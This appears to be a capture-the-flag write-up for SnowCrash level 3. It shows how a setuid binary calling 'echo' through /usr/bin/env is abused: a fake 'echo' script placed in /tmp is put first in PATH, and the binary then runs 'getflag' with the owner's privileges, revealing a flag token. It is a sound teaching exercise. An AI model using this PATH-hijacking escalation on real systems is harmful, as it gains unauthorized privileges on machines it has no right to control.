# Level03

```c
ls -la
total 24
dr-x------ 1 level03 level03  120 Mar  5  2016 .
d--x--x--x 1 root    users    340 Aug 30  2015 ..
-r-x------ 1 level03 level03  220 Apr  3  2012 .bash_logout
-r-x------ 1 level03 level03 3518 Aug 30  2015 .bashrc
-rwsr-sr-x 1 flag03  level03 8627 Mar  5  2016 level03
-r-x------ 1 level03 level03  675 Apr  3  2012 .profile
```

We try to execute the binary:
```c
./level03 
Exploit me
```

We use the command **strings** to find more info on the program :
```
strings level03
...
/usr/bin/env echo Exploit me
...
```
As far as we are, we can see 2 critical informations.
* First one is when we did ```ls -la```, we saw that the owner of the binary is flag03 and there is a 's' in the first part (reserverd for the owner) of the file permissions ```-rws```.
	> In Unix-like systems, the access rights flags setuid and setgid (short for set user identity and set group identity)[1] allow users to run an executable with the file system permissions of the executable's owner or group respectively and to change behaviour in directories.

* The second info is that the program don't exec only ```echo```, but by searching ```echo``` in the PATH ```/usr/bin/env```.

We create a file named ```echo``` in the directory ```/tmp``` and write ```getflag``` in it.\
After that we add /tmp in the PATH
```
level03@SnowCrash:~$ export PATH=/tmp:$PATH
level03@SnowCrash:~$ env
...
PATH=/tmp:/tmp/:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games
...
```

So now the binary will search ```echo``` in ```$PATH``` and will find in ```/tmp``` ```echo``` and will execute it.

```
./level03 
Check flag.Here is your token : qi0maab88jeaj46qoumi7maus
```